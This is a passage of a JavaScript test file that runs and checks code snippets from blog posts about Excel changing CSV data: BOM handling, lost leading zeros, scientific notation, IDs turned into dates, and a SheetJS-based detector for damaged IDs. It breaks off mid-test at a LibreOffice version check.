  for (const s of ["// \"Caf\u00e9\" saved as UTF-8 is the bytes 43 61 66 C3 A9. A program that reads\n// them as Windows-1252, a legacy Western encoding, turns the two bytes\n// of the accented letter into two characters.\nconst bytes = new TextEncoder().encode(\"Caf\\u00e9\");\nnew TextDecoder(\"windows-1252\").decode(bytes); // \"Caf\\u00c3\\u00a9\" (shows as Caf\u00c3\u00a9)\n", "// The byte order mark (BOM): the character U+FEFF at the very start of the\n// text. In UTF-8 it is written as the three bytes EF BB BF.\nconst BOM = \"\\ufeff\";\n\n// Browser only: save CSV text as a UTF-8 file that starts with a BOM.\n// csv: the text from your CSV writer, without a BOM.\nfunction downloadCsvForExcel(csv, filename) {\n  // A second BOM would become an invisible character in the first header.\n  if (csv.startsWith(BOM)) throw new Error(\"csv already starts with a BOM\");\n  const blob = new Blob([BOM + csv], { type: \"text/csv;charset=utf-8\" });\n  const url = URL.createObjectURL(blob);\n  const link = document.createElement(\"a\");\n  link.href = url;\n  link.download = filename;\n  link.click();\n  // Release the blob later, when the browser has had time to read it.\n  setTimeout(() => URL.revokeObjectURL(url), 10_000);\n}\n", "// Node: writeFileSync writes a string as UTF-8, so the BOM becomes EF BB BF.\n// BOM is the constant above; csv is the text from your CSV writer.\nimport { writeFileSync } from \"node:fs\";\n\nwriteFileSync(\"export.csv\", BOM + csv);\n", "import { readFileSync } from \"node:fs\";\n\n// readFileSync(path, \"utf8\") keeps the BOM, so the first header would be\n// \"\\ufeffCode\", which is not equal to \"Code\". Remove it before parsing.\nconst stripBom = (text) => (text.startsWith(BOM) ? text.slice(1) : text);\n\nconst text = stripBom(readFileSync(\"export.csv\", \"utf8\"));\n", "const isNumberText = (text) => /^[+-]?\\d+(\\.\\d+)?$/.test(text);\nconst wholeDigits = (text) => text.replace(/^[+-]?0*/, \"\").split(\".\")[0].length;\n// Zeros at either end only set the size of a number, so they are not significant.\nconst significantDigits = (text) => text.replace(/[+.-]/g, \"\").replace(/^0+|0+$/g, \"\").length;\n\nconst MONTH = \"(jan(uary)?|feb(ruary)?|mar(ch)?|apr(il)?|may|june?|july?|aug(ust)?\" +\n  \"|sep(t(ember)?)?|oct(ober)?|nov(ember)?|dec(ember)?)\";\nconst DATE_SHAPES = [\n  new RegExp(`^${MONTH}[ ./-]?\\\\d{1,4}(,? \\\\d{4})?$`, \"i\"), // SEPT2, Mar-2026, Mar 5, 2026\n  new RegExp(`^\\\\d{1,4}[ ./-]?${MONTH}([ ./-]?\\\\d{1,4})?$`, \"i\"), // 2-Dec, 3MAR26\n  /^\\d{1,2}[/-](\\d{1,2}([/-]\\d{1,4})?|\\d{4})$/, // 12/2, 11-53, 1-2-3, 12/2026\n  /^\\d{4}[/-]\\d{1,2}([/-]\\d{1,2})?$/, // 2026-12, 2026-12-16\n];\n\nconst EXCEL_CHANGES = [\n  { change: \"loses its leading zeros\", test: (t) => /^[+-]?0\\d+(\\.\\d+)?$/.test(t) },\n  { change: \"loses its plus sign\", test: (t) => isNumberText(t) && t.startsWith(\"+\") },\n  { change: \"keeps only 15 significant digits\", test: (t) => isNumberText(t) && significantDigits(t) > 15 },\n  {\n    change: \"is shown in scientific notation\",\n    test: (t) => isNumberText(t) && wholeDigits(t) >= 12 && significantDigits(t) <= 15,\n  },\n  { change: \"becomes a number in scientific notation\", test: (t) => /^[+-]?\\d+(\\.\\d+)?E[+-]?\\d+$/i.test(t) },\n  { change: \"may become a date\", test: (t) => DATE_SHAPES.some((shape) => shape.test(t)) },\n];\n\n// Every way Excel may change this text when it opens the CSV ([] if none).\nfunction excelChanges(text) {\n  return EXCEL_CHANGES.filter((rule) => rule.test(text)).map((rule) => rule.change);\n}\n\n// rows: arrays of cells, header row first (the header is checked too).\n// skipColumns: header names to leave out, such as columns of real dates.\n// Checks strings and whole numbers (number or BigInt), because a CSV holds\n// both as plain digits. Returns one entry per cell Excel may change: row is the\n// row number a spreadsheet shows; column is the header text (undefined\n// for cells to the right of the last header).\nfunction findExcelChanges(rows, skipColumns = []) {\n  const found = [];\n  rows.forEach((row, r) => {\n    row.forEach((cell, c) => {\n      const column = rows[0][c];\n      const checked = typeof cell === \"string\" || typeof cell === \"bigint\" || Number.isInteger(cell);\n      if (!checked || skipColumns.includes(column)) return;\n      const value = String(cell);\n      const changes = excelChanges(value);\n      if (changes.length) found.push({ row: r + 1, column, value, changes });\n    });\n  });\n  return found;\n}\n", "const rows = [\n  [\"Code\", \"Tracking\", \"Part\", \"Shipped\", \"Qty\"],\n  [\"00123\", \"12345678901234567890\", \"12E3\", \"2026-12-16\", 5],\n  [\"123\", \"0.5\", \"SEPT2\", \"2026-12-17\", 0],\n];\nconst found = findExcelChanges(rows, [\"Shipped\"]);\n// [\n//   { row: 2, column: \"Code\", value: \"00123\", changes: [\"loses its leading zeros\"] },\n//   { row: 2, column: \"Tracking\", value: \"12345678901234567890\", changes: [\"keeps only 15 significant digits\"] },\n//   { row: 2, column: \"Part\", value: \"12E3\", changes: [\"becomes a number in scientific notation\"] },\n//   { row: 3, column: \"Part\", value: \"SEPT2\", changes: [\"may become a date\"] }\n// ]\n\nconst columns = [...new Set(found.map((item) => item.column))];\n// [\"Code\", \"Tracking\", \"Part\"]\n", "// npm install https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz\nimport * as XLSX from \"xlsx\";\n\nfunction toText(value, column, rowNumber) {\n  if (value === null || value === undefined || typeof value === \"string\") return value;\n  if (typeof value === \"bigint\" || Number.isSafeInteger(value)) return String(value);\n  if (Number.isFinite(value) && !Number.isInteger(value)) return String(value);\n  // Dates and booleans have no single right text, and an integer above\n  // Number.MAX_SAFE_INTEGER may already have lost digits.\n  throw new TypeError(`${column}, row ${rowNumber}: pass this value as a string`);\n}\n\n// rows: arrays of cells, header row first. textColumns: header names whose\n// values must stay exactly as written, such as codes and IDs.\nfunction toXlsx(rows, textColumns) {\n  const header = rows[0] ?? [];\n  const indexes = textColumns.map((name) => {\n    const index = header.indexOf(name);\n    if (index === -1) throw new Error(\"No column named \" + name);\n    if (index !== header.lastIndexOf(name)) throw new Error(\"More than one column named \" + name);\n    return index;\n  });\n  const prepared = rows.map((row, r) =>\n    r === 0 ? row : row.map((value, c) => (indexes.includes(c) ? toText(value, header[c], r + 1) : value)),\n  );\n  const sheet = XLSX.utils.aoa_to_sheet(prepared); // strings become text cells\n  for (const c of indexes) {\n    for (let r = 1; r < rows.length; r++) {\n      const cell = sheet[XLSX.utils.encode_cell({ r, c })];\n      // \"@\" is Excel's Text format: a value typed here later stays text too.\n      if (cell) cell.z = \"@\";\n    }\n  }\n  const workbook = XLSX.utils.book_new();\n  XLSX.utils.book_append_sheet(workbook, sheet, \"Export\");\n  return workbook;\n}\n\n// Browser: this starts a download.\nXLSX.writeFile(toXlsx(rows, [\"Code\", \"Tracking\", \"Part\"]), \"export.xlsx\");\n", "import { writeFileSync } from \"node:fs\";\n\nconst workbook = toXlsx(rows, [\"Code\", \"Tracking\", \"Part\"]);\nwriteFileSync(\"export.xlsx\", XLSX.write(workbook, { type: \"buffer\", bookType: \"xlsx\" }));\n"]) assert(!/[\u0000-\u0009\u000b-\u001f\u007f-\u00a0\u00ad\u200b-\u200f\u2028-\u202e\u2060-\u2064\ufeff]/.test(s));
});
}

// --- blog/find-ids-damaged-by-excel-javascript ---
{
const diFs = require("fs"), diPath = require("path"), diOs = require("os");
const diX = require(process.env.XLSX_MODULE || "xlsx");
const noImport = (src) => src.replace('import * as XLSX from "xlsx";\n', "");
const diRead = new Function("XLSX", noImport("import * as XLSX from \"xlsx\";\n\n// The text to check for one cell.\nfunction idText(cell) {\n  // A date as displayed, such as \"2-Sep\". SheetJS gives no text for some formats.\n  if (cell.t === \"d\") return cell.w ?? \"(date)\";\n  if (cell.t === \"e\") return cell.w ?? \"#ERROR\"; // #N/A, whose stored value is 42\n  if (cell.t !== \"n\") return String(cell.v).trim();\n  // A format such as 00000 displays the number 123 as \"00123\". Keep those zeros.\n  if (/^0\\d+$/.test(cell.w) && Number(cell.w) === cell.v) return cell.w;\n  return String(cell.v); // the stored number, not the displayed 4.90123E+12\n}\n\n// data: an ArrayBuffer or Uint8Array with an .xlsx or .csv file.\n// Reads one column of the first sheet and skips its empty cells.\n// header: the exact column name. headerRow: the row number Excel shows.\nfunction readIdColumn(data, header, headerRow = 1) {\n  // raw: keep CSV cells as text. codepage 65001: read CSV as UTF-8.\n  // cellDates: mark date cells in .xlsx as \"d\".\n  const workbook = XLSX.read(data, { raw: true, codepage: 65001, cellDates: true });\n  const sheet = workbook.Sheets[workbook.SheetNames[0]];\n  if (!sheet[\"!ref\"]) throw new Error(\"The first sheet is empty\");\n  const { e: end } = XLSX.utils.decode_range(sheet[\"!ref\"]);\n  const cellAt = (r, c) => sheet[XLSX.utils.encode_cell({ r, c })];\n\n  let column = 0;\n  while (column <= end.c && String(cellAt(headerRow - 1, column)?.v).trim() !== header) column++;\n  if (column > end.c) throw new Error(\"No column named \" + header);\n\n  const cells = [];\n  // SheetJS counts rows from 0, so headerRow is the first row below the header.\n  for (let r = headerRow; r <= end.r; r++) {\n    const cell = cellAt(r, column);\n    const text = cell && cell.v !== undefined ? idText(cell) : \"\";\n    if (text) cells.push({ row: r + 1, text, isDate: cell.t === \"d\" });\n  }\n  return cells;\n}\n") + "\nreturn { idText, readIdColumn };")(diX);
const diFind = new Function("const SCIENTIFIC = /^\\d(?:[.,](\\d{1,20}))?E[+-]\\d{2,3}$/i; // 4.90123E+12 or 4,90123E+12\nconst SIX_THEN_ZEROS = /^[1-9]\\d{5}0{6,}$/; // 4901230000000: 4.90123E+12 saved again\nconst ENDS_IN_ZEROS = /^0*[1-9]\\d{14}0+$/; // 16 or more digits, zeros after the 15th\nconst MONTH = \"(Jan|Feb|Mar|Apr|May|Jun|Jul|Aug|Sep|Oct|Nov|Dec)\";\nconst DATE_TEXT = new RegExp(\n  `^(\\\\d{1,2}-${MONTH}(-\\\\d{2,4})?|${MONTH}-\\\\d{2}` +\n  \"|\\\\d{1,2}/\\\\d{1,2}/(\\\\d{2}|\\\\d{4})|\\\\d{1,2}\\\\.\\\\d{1,2}\\\\.\\\\d{4}|\\\\d{1,2}-\\\\d{1,2}-\\\\d{4}|\\\\d{4}[/-]\\\\d{1,2}[/-]\\\\d{1,2})$\", \"i\",\n); // 2-Sep, 2-Sep-26, Sep-26, 9/2/2026, 02.09.2026, 02-09-2026, 2026-09-02, 2026/9/2\n\n// The number Excel makes of an ID: no leading zeros, and zeros after the\n// 15th digit. Returns null for IDs that Excel does not read as a number.\nfunction asExcelNumber(id) {\n  if (/^\\d+$/.test(id)) {\n    const digits = id.replace(/^0+/, \"\");\n    return Number(digits.slice(0, 15).padEnd(digits.length, \"0\"));\n  }\n  const number = /^\\d+(\\.\\d+)?E[+-]?\\d+$/i.test(id) ? Number(id) : NaN; // 12E3\n  return Number.isFinite(number) ? number : null;\n}\n\n// The date Excel makes of SEPT2, MAR-1 or MARCH1: \"2-sep\", \"1-mar\". Otherwise null.\nconst MONTH_CODE = /^(Jan(?:uary)?|Feb(?:ruary)?|Mar(?:ch)?|Apr(?:il)?|May|June?|July?|Aug(?:ust)?|Sept?(?:ember)?|Oct(?:ober)?|Nov(?:ember)?|Dec(?:ember)?)-?(\\d{1,2})$/i;\nfunction asExcelDate(id) {\n  const [, month, day] = MONTH_CODE.exec(id) ?? [];\n  return day >= 1 && day <= 31 ? `${Number(day)}-${month.slice(0, 3).toLowerCase()}` : null;\n}\n\n// cells: [{ row, text, isDate }]. Pass at least one option if you can:\n//   length: the number of digits, if every ID has the same number of them.\n//   knownIds: the IDs you already store, as strings.\n// Returns the suspicious cells. candidates: the IDs each one may have been.\n// With knownIds, only stored IDs are suggested, even if you also pass length.\nfunction findDamagedIds(cells, { length = 0, knownIds = [] } = {}) {\n  const known = new Set(knownIds.map(String));\n  const idsByNumber = new Map();\n  const idsByDate = new Map();\n  for (const id of known) {\n    const date = asExcelDate(id);\n    if (date) idsByDate.set(date, [...(idsByDate.get(date) ?? []), id]);\n    const number = asExcelNumber(id);\n    if (number === null) continue;\n    if (!idsByNumber.has(number)) idsByNumber.set(number, []);\n    idsByNumber.get(number).push(id);\n  }\n\n  // Known IDs by how they look in scientific notation. Each number of decimals\n  // gets its own index, built the first time a cell needs it.\n  const indexes = new Map();\n  function idsShownAs(number, decimals) {\n    if (!indexes.has(decimals)) {\n      const index = new Map();\n      for (const [idNumber, ids] of idsByNumber) {\n        const shown = idNumber.toExponential(decimals);\n        if (!index.has(shown)) index.set(shown, []);\n        for (const id of ids) index.get(shown).push(id);\n      }\n      indexes.set(decimals, index);\n    }\n    return indexes.get(decimals).get(number.toExponential(decimals)) ?? [];\n  }\n\n  // 4.9E+12 may be 4.90000E+12 without its zeros, or any ID rounded to 4.9.\n  // List the first kind first.\n  function closestFirst(number, decimals) {\n    const all = idsShownAs(number, decimals);\n    return decimals < 5 ? [...new Set([...idsShownAs(number, 5), ...all])] : all;\n  }\n\n  // Known IDs that would look like this text after Excel converted them.\n  function matchesFor(text) {\n    const scientific = SCIENTIFIC.exec(text);\n    if (scientific) return closestFirst(Number(text.replace(\",\", \".\")), (scientific[1] ?? \"\").length);\n    if (SIX_THEN_ZEROS.test(text)) {\n      // 4901200000000 was 4.9012E+12: as many decimals as digits are left, minus one.\n      return closestFirst(Number(text), text.replace(/0+$/, \"\").length - 1);\n    }\n    return idsByNumber.get(asExcelNumber(text)) ?? [];\n  }\n\n  const matches = new Map(); // so that a repeated text is looked up once\n  const found = [];\n  for (const { row, text, isDate = false } of cells) {\n    const onlyDigits = /^\\d+$/.test(text);\n    // False for \"00123\" or 17 digits without zeros at the end: Excel would have changed them.\n    const mayBeConverted = onlyDigits && String(asExcelNumber(text)) === text;\n    let problem = null;\n    let candidates = [];\n    if (isDate || DATE_TEXT.test(text)) {\n      problem = \"date\";\n      candidates = [...(known.has(text) ? [text] : []), ...(idsByDate.get(text.toLowerCase()) ?? [])];\n    } else {\n      if (!matches.has(text)) matches.set(text, matchesFor(text));\n      candidates = matches.get(text);\n      if (SCIENTIFIC.test(text)) problem = \"scientific notation\";\n      else if (SIX_THEN_ZEROS.test(text)) problem = \"zeros after digit 6\";\n      else if (ENDS_IN_ZEROS.test(text)) problem = \"zeros after digit 15\";\n      else if (onlyDigits && text.length < length) problem = \"too short\";\n      else if (mayBeConverted && candidates.some((id) => /^0\\d/.test(id) && id.length > text.length)) problem = \"too short\";\n      else if (mayBeConverted && candidates.some((id) => id !== text)) problem = \"code read as a number\"; // 123E5\n    }\n    // Not damaged: the text is an ID you store and fits no other one.\n    if (known.has(text) && candidates.every((id) => id === text)) continue;\n    // Without stored IDs, a fixed length is enough to put the zeros back.\n    if (problem === \"too short\" && known.size === 0) candidates = [text.padStart(length, \"0\")];\n    if (problem) found.push({ row, text, problem, candidates });\n  }\n  return found;\n}\n" + "\nreturn { asExcelNumber, findDamagedIds, SCIENTIFIC, DATE_TEXT };")();
const { readIdColumn } = diRead, { findDamagedIds, asExcelNumber } = diFind;
const diComment = (src) => src.split("\n").filter((l) => l.startsWith("//")).map((l) => l.slice(3)).join("\n");
const one = (text, options) => findDamagedIds([{ row: 2, text }], options)[0];
const diBook = (rows, formats = {}) => {
  const ws = diX.utils.aoa_to_sheet(rows);
  for (const [a, z] of Object.entries(formats)) ws[a].z = z;
  return diX.write({ SheetNames: ["S"], Sheets: { S: ws } }, { type: "buffer", bookType: "xlsx" });
};
ok("di: reading the CSV with and without raw gives what the comments say", () => {
  const src = noImport("import * as XLSX from \"xlsx\";\n\nconst csv = \"Code\\n4.90123E+12\\n00123\\n\";\n\nconst converted = XLSX.read(csv, { type: \"string\" });\nXLSX.utils.sheet_to_json(converted.Sheets.Sheet1, { header: 1 });\n// [[\"Code\"], [4901230000000], [123]]\n\nconst asText = XLSX.read(csv, { type: \"string\", raw: true });\nXLSX.utils.sheet_to_json(asText.Sheets.Sheet1, { header: 1 });\n// [[\"Code\"], [\"4.90123E+12\"], [\"00123\"]]\n").replace(/^XLSX\.utils/gm, "results.push(XLSX.utils").replace(/\{ header: 1 \}\);/g, "{ header: 1 }));");
  const results = [];
  new Function("XLSX", "results", src)(diX, results);
  const want = src.split("\n").filter((l) => l.startsWith("//")).map((l) => eval(l.slice(3)));
  assert.strictEqual(want.length, 2);
  assert.deepStrictEqual(results, want);
});
ok("di: the stored-ID example gives what the comment says", () => {
  const src = "const csv = [\n  \"Code\", \"4.90123E+12\", \"4512345678906\", \"123\", \"12345678901234500000\", \"2-Sep\", \"1.23E+07\",\n].join(\"\\n\");\nconst cells = readIdColumn(new TextEncoder().encode(csv), \"Code\");\n\nconst knownIds = [\n  \"4901234567894\", \"4901229999990\", \"4512345678906\", \"00123\", \"12345678901234567890\", \"SEPT2\", \"123E5\",\n];\nfindDamagedIds(cells, { knownIds });\n// [\n//   { row: 2, text: \"4.90123E+12\", problem: \"scientific notation\", candidates: [\"4901234567894\", \"4901229999990\"] },\n//   { row: 4, text: \"123\", problem: \"too short\", candidates: [\"00123\"] },\n//   { row: 5, text: \"12345678901234500000\", problem: \"zeros after digit 15\", candidates: [\"12345678901234567890\"] },\n//   { row: 6, text: \"2-Sep\", problem: \"date\", candidates: [\"SEPT2\"] },\n//   { row: 7, text: \"1.23E+07\", problem: \"scientific notation\", candidates: [\"123E5\"] }\n// ]\n";
  const got = new Function("readIdColumn", "findDamagedIds", src.replace("\nfindDamagedIds(", "\nreturn findDamagedIds("))(readIdColumn, findDamagedIds);
  assert.deepStrictEqual(got, eval("(" + diComment(src) + ")"));
});
ok("di: the fixed-length example gives what the comment says", () => {
  const src = "const zipCells = [{ row: 2, text: \"501\" }, { row: 3, text: \"10001\" }];\nfindDamagedIds(zipCells, { length: 5 });\n// [{ row: 2, text: \"501\", problem: \"too short\", candidates: [\"00501\"] }]\n";
  const got = new Function("findDamagedIds", src.replace("\nfindDamagedIds(", "\nreturn findDamagedIds("))(findDamagedIds);
  assert.deepStrictEqual(got, eval("(" + diComment(src) + ")"));
});
ok("di: the table rows give what the post says (no options)", () => {
  for (const [text, want] of [["4.90123E+12", "scientific notation"], ["4901230000000", "zeros after digit 6"], ["1.23E+07", "scientific notation"], ["12345678901234500000", "zeros after digit 15"], ["1234567890123450", "zeros after digit 15"], ["2-Sep", "date"], ["9/2/2026", "date"], ["123", "not reported"], ["12E3", "not reported"], ["4901234567894", "not reported"], ["1234567890123456", "not reported"]]) assert.strictEqual(one(text)?.problem ?? "not reported", want, text);
});
ok("di: undamaged and unrelated text is not reported", () => {
  for (const t of ["4901234567894", "00123", "12E3", "SEPT2", "123456789012345", "1234567890123456", "A-100", "1.10", "4.9E12", "12/2", "Sept-2", "", "E+12", "9/2/202"])
    assert.strictEqual(one(t), undefined, t);
});
ok("di: a stored ID that fits nothing else is not reported", () => {
  for (const id of ["1234567890123450", "2-Sep", "4.9E+12", "123"]) assert.strictEqual(one(id, { knownIds: [id] }), undefined, id);
  assert.strictEqual(one("123", { knownIds: ["123"], length: 5 }), undefined);
  // But a second stored ID that Excel turns into the same text is.
  assert.deepStrictEqual(one("123", { knownIds: ["123", "00123"] }).candidates, ["123", "00123"]);
  assert.strictEqual(one("00123", { knownIds: ["123", "00123"] }), undefined);
  assert.deepStrictEqual(one("1234567890123450", { knownIds: ["1234567890123450", "1234567890123456"] }).candidates, ["1234567890123450", "1234567890123456"]);
});
ok("di: an E code stored as a number in .xlsx is found", () => {
  const cells = readIdColumn(diBook([["Code"], [12300000], [12300001]]), "Code");
  assert.deepStrictEqual(findDamagedIds(cells, { knownIds: ["123E5", "12300001"] }), [{ row: 2, text: "12300000", problem: "code read as a number", candidates: ["123E5"] }]);
  // Text that Excel would have changed was not converted, so it is left alone.
  assert.strictEqual(one("00123", { knownIds: ["123"] }), undefined);
  assert.strictEqual(one("12345678901234567", { knownIds: ["12345678901234599"] }), undefined);
  assert.strictEqual(one("12300000", { knownIds: ["55"] }), undefined);
});
ok("di: damage that was saved again is found", () => {
  assert.deepStrictEqual(one("4901230000000", { knownIds: ["4901234567894"], length: 13 }), { row: 2, text: "4901230000000", problem: "zeros after digit 6", candidates: ["4901234567894"] });
  assert.strictEqual(one("4901230000000", { knownIds: ["4901230000000"] }), undefined);
  assert.deepStrictEqual(one("12345600000000000000", { knownIds: ["12345601234567890123"] }).candidates, ["12345601234567890123"]);
  for (const t of ["49012300000", "4901231000000", "9999999999999"]) assert.strictEqual(one(t, { knownIds: ["55"] }), undefined, t);
});
ok("di: shorter scientific forms list the closest stored IDs first", () => {
  assert.deepStrictEqual(one("4.9E+12", { knownIds: ["4912345678901", "4900000123456"] }).candidates, ["4900000123456", "4912345678901"]);
  assert.deepStrictEqual(one("4.9012E+12", { knownIds: ["4901234567894", "4901200123456", "4902000000001"] }).candidates, ["4901200123456", "4901234567894"]);
  // 4.90E+12 saved again as a number.
  assert.deepStrictEqual(one("4900000000000", { knownIds: ["4901234567894", "4900000123456", "4912345678901"] }).candidates, ["4900000123456", "4901234567894", "4912345678901"]);
  // The same damage gives the same candidates, in short form and saved again.
  const knownIds = ["4901234567894", "4912345678901", "4950000000001"];
  for (const [short, long] of [["5E+12", "5000000000000"], ["4.9E+12", "4900000000000"], ["4.901E+12", "4901000000000"], ["4.9012E+12", "4901200000000"]]) {
    assert.deepStrictEqual(one(short, { knownIds }).candidates, one(long, { knownIds }).candidates, short);
    assert(one(long, { knownIds }).candidates.length > 0, long);
  }
  // Six digits left: not widened to three.
  assert.deepStrictEqual(one("4901230000000", { knownIds: ["4902234567894"] }).candidates, []);
});
ok("di: 5,000 equal short forms against 20,000 stored IDs stay fast", () => {
  const knownIds = Array.from({ length: 20000 }, (_, i) => String(4901230000000 + i));
  const start = Date.now();
  const found = findDamagedIds(Array.from({ length: 5000 }, (_, i) => ({ row: i + 2, text: "4.9E+12" })), { knownIds });
  assert(found.length === 5000 && found[4999].candidates.length === 20000);
  assert(Date.now() - start < 2000, String(Date.now() - start));
});
ok("di: labels and real round IDs", () => {
  assert.strictEqual(one("1", { knownIds: ["1E0"] }).problem, "code read as a number");
  assert.strictEqual(one("1", { knownIds: ["01"] }).problem, "too short");
  assert.strictEqual(one("100000000000").problem, "zeros after digit 6");
  assert.strictEqual(one("100000000000", { knownIds: ["100000000000"] }), undefined);
});
ok("di: month codes are matched to dates", () => {
  const knownIds = ["SEPT2", "Sep-02", "MARCH1", "MAR-1", "MARK1", "DEC32", "JUN0", "SEP2X", "12/2", "SEPTEMBER2"];
  assert.deepStrictEqual(one("2-Sep", { knownIds }).candidates, ["SEPT2", "Sep-02", "SEPTEMBER2"]);
  assert.deepStrictEqual(one("1-mar", { knownIds }).candidates, ["MARCH1", "MAR-1"]);
  for (const t of ["2-Dec", "Dec-32", "2-Sep-26", "9/2/2026"]) assert.deepStrictEqual(one(t, { knownIds }).candidates, [], t);
  assert.deepStrictEqual(one("2-Sep", { knownIds: ["2-Sep", "SEPT2"] }).candidates, ["2-Sep", "SEPT2"]);
  const cells = readIdColumn(diBook([["Code"], [46267]], { A2: "d-mmm" }), "Code");
  assert.deepStrictEqual(findDamagedIds(cells, { knownIds }), [{ row: 2, text: "2-Sep", problem: "date", candidates: ["SEPT2", "Sep-02", "SEPTEMBER2"] }]);
});
ok("di: empty cells are skipped and the header is case-sensitive", () => {
  const csv = new TextEncoder().encode("Code,Qty\n1,1\n,2\n3,3\n");
  assert.deepStrictEqual(readIdColumn(csv, "Code").map((c) => c.row), [2, 4]);
  assert.throws(() => readIdColumn(csv, "code"), /No column named code/);
});
ok("di: negative exponents and numeric stored IDs", () => {
  assert.deepStrictEqual(one("1.2E-09", { knownIds: ["12E-10"] }).candidates, ["12E-10"]);
  assert.deepStrictEqual(one("1.23E+05", { knownIds: [123000, 5] }).candidates, ["123000"]);
});
ok("di: a UTF-8 CSV with a non-ASCII header is read, with and without a BOM", () => {
  for (const bom of ["", "\ufeff"]) assert.deepStrictEqual(readIdColumn(new TextEncoder().encode(bom + "C\u00f3digo,\u30b3\u30fc\u30c9\n1,00123\n"), "\u30b3\u30fc\u30c9"), [{ row: 2, text: "00123", isDate: false }]);
});
ok("di: error cells keep their text", () => {
  const ws = diX.utils.aoa_to_sheet([["Code"], ["x"]]);
  ws.A2 = { t: "e", v: 42, w: "#N/A" };
  const buf = diX.write({ SheetNames: ["S"], Sheets: { S: ws } }, { type: "buffer", bookType: "xlsx" });
  const cells = readIdColumn(buf, "Code");
  assert.deepStrictEqual(cells, [{ row: 2, text: "#N/A", isDate: false }]);
  assert.deepStrictEqual(findDamagedIds(cells, { length: 5 }), []);
});
ok("di: decimal comma and more date shapes", () => {
  assert.deepStrictEqual(one("4,90123E+12", { knownIds: ["4901234567894"] }), { row: 2, text: "4,90123E+12", problem: "scientific notation", candidates: ["4901234567894"] });
  const cells = readIdColumn(new TextEncoder().encode("Code;Qty\n4,90123E+12;1\n00123;2\n"), "Code");
  assert.deepStrictEqual(cells.map((c) => c.text), ["4,90123E+12", "00123"]);
  for (const t of ["02.09.2026", "02-09-2026", "2026/9/2", "2026-09-02", "Sep-26", "2-Sep-26", "9/2/26"]) assert.strictEqual(one(t).problem, "date", t);
  for (const t of ["1.2.3", "1.10.20"]) assert.strictEqual(one(t), undefined, t);
});
ok("di: 10,000 damaged cells against 50,000 stored IDs stay fast", () => {
  const knownIds = Array.from({ length: 50000 }, (_, i) => String(4901200000000 + i * 1000));
  const cells = Array.from({ length: 10000 }, (_, i) => ({ row: i + 2, text: "4.9" + String(i).padStart(5, "0") + "E+12" }));
  const start = Date.now();
  assert.strictEqual(findDamagedIds(cells, { knownIds }).length, 10000);
  assert(Date.now() - start < 5000);
});
ok("di: 100,000 stored IDs with the same first six digits stay fast", () => {
  const knownIds = Array.from({ length: 100000 }, (_, i) => String(4901230000000 + i));
  const start = Date.now();
  assert.strictEqual(one("4.90123E+12", { knownIds }).candidates.length, 100000);
  assert(Date.now() - start < 3000, String(Date.now() - start));
});
ok("di: candidates from stored IDs", () => {
  assert.deepStrictEqual(one("123", { knownIds: ["0123", "00123", "1234"] }).candidates, ["0123", "00123"]);
  assert.deepStrictEqual(one("501", { length: 5, knownIds: ["00502"] }), { row: 2, text: "501", problem: "too short", candidates: [] });
  assert.deepStrictEqual(one("1234567890123450000", { knownIds: ["01234567890123456789"] }).candidates, ["01234567890123456789"]);
  assert.deepStrictEqual(one("1E+12", { knownIds: ["1000000000000", "1200000000000", "1600000000000"] }).candidates, ["1000000000000", "1200000000000"]);
  assert.deepStrictEqual(one("1.20E+04", { knownIds: ["12E3", "12000", "1.2E4", "012E3"] }).candidates, ["12E3", "12000", "1.2E4", "012E3"]);
  assert.deepStrictEqual(one("1.2345678901234e+24", { knownIds: ["1234567890123499999999999"] }).candidates, []);
  assert.deepStrictEqual(one("1.23456789012345e+24", { knownIds: ["1234567890123459999999999"] }).candidates, ["1234567890123459999999999"]);
  assert.deepStrictEqual(findDamagedIds([], {}), []);
  assert.strictEqual(asExcelNumber("1E999"), null); assert.strictEqual(asExcelNumber("SKU-1"), null);
  assert.strictEqual(asExcelNumber("000"), 0);
});
ok("di: ten million 13-digit IDs fit 4.90123E+12", () => {
  const fits = (n) => n.toExponential(5) === "4.90123e+12";
  assert(fits(4901225000000) && !fits(4901224999999) && fits(4901234999999) && !fits(4901235000000));
  assert.strictEqual(4901235000000 - 4901225000000, 10000000);
});
ok("di: readIdColumn on .xlsx keeps stored numbers, formats and dates", () => {
  const buf = diBook([["Name", " Code "], ["a", 4901234567894], ["b", 123], ["c", 46267], ["d", "00123 "], ["e"], ["f", 12345678901234500000], ["g", 1.2345678901234e24], ["h", 12000], ["i", 123], ["j", true]],
    { B3: "00000", B4: "d-mmm", B9: "0.00E+00" });
  const cells = readIdColumn(buf, "Code");
  assert.deepStrictEqual(cells, [
    { row: 2, text: "4901234567894", isDate: false }, { row: 3, text: "00123", isDate: false }, { row: 4, text: "2-Sep", isDate: true },
    { row: 5, text: "00123", isDate: false }, { row: 7, text: "12345678901234500000", isDate: false }, { row: 8, text: "1.2345678901234e+24", isDate: false },
    { row: 9, text: "12000", isDate: false }, { row: 10, text: "123", isDate: false }, { row: 11, text: "true", isDate: false }]);
  assert.deepStrictEqual(findDamagedIds(cells, { length: 5 }).map((f) => [f.row, f.problem]), [[4, "date"], [7, "zeros after digit 15"], [8, "scientific notation"], [10, "too short"]]);
  // The displayed text loses digits that the stored number still has.
  assert.strictEqual(diX.read(buf).Sheets.S.B2.w, "4.90123E+12");
  // A date format that DATE_TEXT does not know is still reported, because of the cell type.
  const odd = readIdColumn(diBook([["Code"], [46267]], { A2: "yyyy.mm.dd" }), "Code");
  assert.strictEqual(findDamagedIds(odd)[0].problem, "date");
  assert(["2026.09.02", "(date)"].includes(odd[0].text), odd[0].text);
  // Without cellDates the same cell is an ordinary-looking five-digit number.
  assert.strictEqual(diX.read(diBook([["Code"], [46267]], { A2: "d-mmm" })).Sheets.S.A2.v, 46267);
});
ok("di: readIdColumn rejects a missing column and an empty sheet, and finds offset data", () => {
  assert.throws(() => readIdColumn(diBook([["Code"], ["1"]]), "SKU"), (e) => e.message === "No column named SKU");
  assert.throws(() => readIdColumn(diBook([]), "Code"), /^Error: The first sheet is empty$/);
  const ws = diX.utils.aoa_to_sheet([["Code"], ["7"]], { origin: "C4" });
  const buf = diX.write({ SheetNames: ["S"], Sheets: { S: ws } }, { type: "buffer", bookType: "xlsx" });
  assert.throws(() => readIdColumn(buf, "Code"), /No column named Code/);
  assert.deepStrictEqual(readIdColumn(buf, "Code", 4), [{ row: 5, text: "7", isDate: false }]);
});
ok("di: LibreOffice Calc damage is found after a CSV is opened and saved again", () => {
  const { execFileSync } = require("child_process");
  try { execFileSync("soffice", ["--version"], { encoding: "utf8" }); }
